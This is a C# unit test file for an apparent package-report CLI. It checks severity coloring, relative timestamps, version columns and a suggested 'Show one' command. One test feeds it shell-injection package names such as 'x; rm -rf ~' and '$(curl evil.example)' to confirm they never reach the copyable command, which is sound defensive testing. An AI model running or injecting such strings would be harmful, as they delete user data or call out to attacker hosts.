using Odyssey.ConsoleUi.Output;
using Odyssey.OpenCli.Commands.Report;
using Odyssey.OpenCli.Output;
using Odyssey.OpenCli.Store;
using Odyssey.OpenCli.Tests.Commands.Scan;
using Odyssey.Reporting.Models;

namespace Odyssey.OpenCli.Tests.Commands.Report;

public sealed class ReportListColorTests
{
    private static readonly ChangeReportRecord[] Reports =
        [Record("a", Severity.Critical), Record("b", Severity.High), Record("c", Severity.Medium), Record("d", Severity.Low)];

    [Test]
    public async Task List_ColorOn_InksEachSeverityWord()
    {
        var colored = Render(color: true);

        await Assert.That(colored).Contains(Ink.Critical.Ansi("Critical"));
        await Assert.That(colored).Contains(Ink.Warning.Ansi("High"));
        await Assert.That(colored).Contains(Ink.Dim.Ansi("Low"));
        await Assert.That(colored).Contains(" Medium ").Because("Medium prints in the terminal's normal color");
    }

    [Test]
    public async Task List_ColorOn_ReadsTheSameWithoutItsColor()
    {
        await Assert.That(ScanColorTests.WithoutColor(Render(color: true))).IsEqualTo(Render(color: false));
    }

    [Test]
    public async Task List_AllColorOn_DimsTheSuppressedWordOnly()
    {
        var stdout = new StringWriter();
        var rows = new[] { Record("a", Severity.Medium) with { IsSuppressed = true }, Record("b", Severity.Medium) };

        ReportListTextWriter.Write(OutputContext.Text(stdout) with { Color = true }, "/repo", rows, withStatus: true, Now);

        await Assert.That(stdout.ToString()).Contains(Ink.Dim.Ansi("suppressed"));
    }

    [Test]
    [Arguments(30, "just now")]
    [Arguments(60, "1m ago")]
    [Arguments(3 * 3600, "3h ago")]
    [Arguments(47 * 3600, "1d ago")]
    [Arguments(40 * 86400, "40d ago")]
    public async Task List_Generated_IsHowLongAgo(int secondsAgo, string expected)
    {
        var stdout = new StringWriter();
        var row = Record("a", Severity.Low) with { GeneratedAt = Now.AddSeconds(-secondsAgo) };

        ReportListTextWriter.Write(OutputContext.Text(stdout), "/repo", [row], withStatus: false, Now);

        await Assert.That(stdout.ToString()).Contains($" {expected} ")
            .Because("the list is read at the moment it is printed, and --json keeps the timestamp");
    }

    [Test]
    public async Task List_AReportOnTheCurrentVersion_HasNoToVersion()
    {
        var stdout = new StringWriter();
        var row = Record("a", Severity.Critical) with { FromVersion = "1.2.5", ToVersion = "1.2.5" };

        ReportListTextWriter.Write(OutputContext.Text(stdout), "/repo", [row], withStatus: false, Now);

        await Assert.That(stdout.ToString()).Contains("1.2.5").And.Contains(" — ");
        await Assert.That(stdout.ToString().Split("1.2.5").Length).IsEqualTo(2)
            .Because("the same version under From and To reads as an upgrade to itself");
    }

    [Test]
    [Arguments(false, "Show one: ody report show npm:a")]
    [Arguments(true, "Show one: report show npm:a")]
    public async Task List_NamesTheCommandForOneReportAsItIsTypedHere(bool inTheShell, string expected)
    {
        var stdout = new StringWriter();

        ReportListTextWriter.Write(OutputContext.Text(stdout) with { Interactive = inTheShell }, "/repo", Reports, withStatus: false, Now);

        await Assert.That(stdout.ToString().TrimEnd()).EndsWith(expected)
            .Because("the shell takes commands without the ody prefix");
    }

    [Test]
    [Arguments("x; rm -rf ~")]
    [Arguments("$(curl evil.example)")]
    [Arguments("a`id`")]
    [Arguments("a b")]
    public async Task List_APackageNameAShellWouldRun_IsNeverPutInTheCommand(string hostile)
    {
        var stdout = new StringWriter();
        var rows = new[] { Record(hostile, Severity.Critical), Record("@scope/safe.name", Severity.Low) };

        ReportListTextWriter.Write(OutputContext.Text(stdout), "/repo", rows, withStatus: false, Now);
        var onlyHostile = new StringWriter();
        ReportListTextWriter.Write(OutputContext.Text(onlyHostile), "/repo", [rows[0]], withStatus: false, Now);

        await Assert.That(stdout.ToString()).Contains("Show one: ody report show npm:@scope/safe.name")
            .Because("the name comes from the scanned repository, and the line is there to be copied into a shell");
        await Assert.That(onlyHostile.ToString()).Contains("Show one: ody report show <ecosystem:name>");
    }

    private static readonly DateTime Now = new(2026, 5, 24, 13, 0, 0, DateTimeKind.Utc);

    private static string Render(bool color)
    {
        var stdout = new StringWriter();
        ReportListTextWriter.Write(OutputContext.Text(stdout) with { Color = color }, "/repo", Reports, withStatus: false, Now);
        return stdout.ToString();
    }

    private static ChangeReportRecord Record(string identifier, Severity severity) =>
        new()
        {
            IntegrationId = Guid.NewGuid(),
            Ecosystem = "npm",
            Identifier = identifier,
            FromVersion = "1.0.0",
            ToVersion = "2.0.0",
            GeneratedAt = new DateTime(2026, 5, 24, 12, 0, 0, DateTimeKind.Utc),
            Content = new ChangeReportContent(
                new DateTime(2026, 1, 1, 0, 0, 0, DateTimeKind.Utc),
                new ChangeReportResult("Summary.", severity, new ChangeReportMetadata([], [], [], [])),
                [],
                ["package.json"],
                []),
        };
}
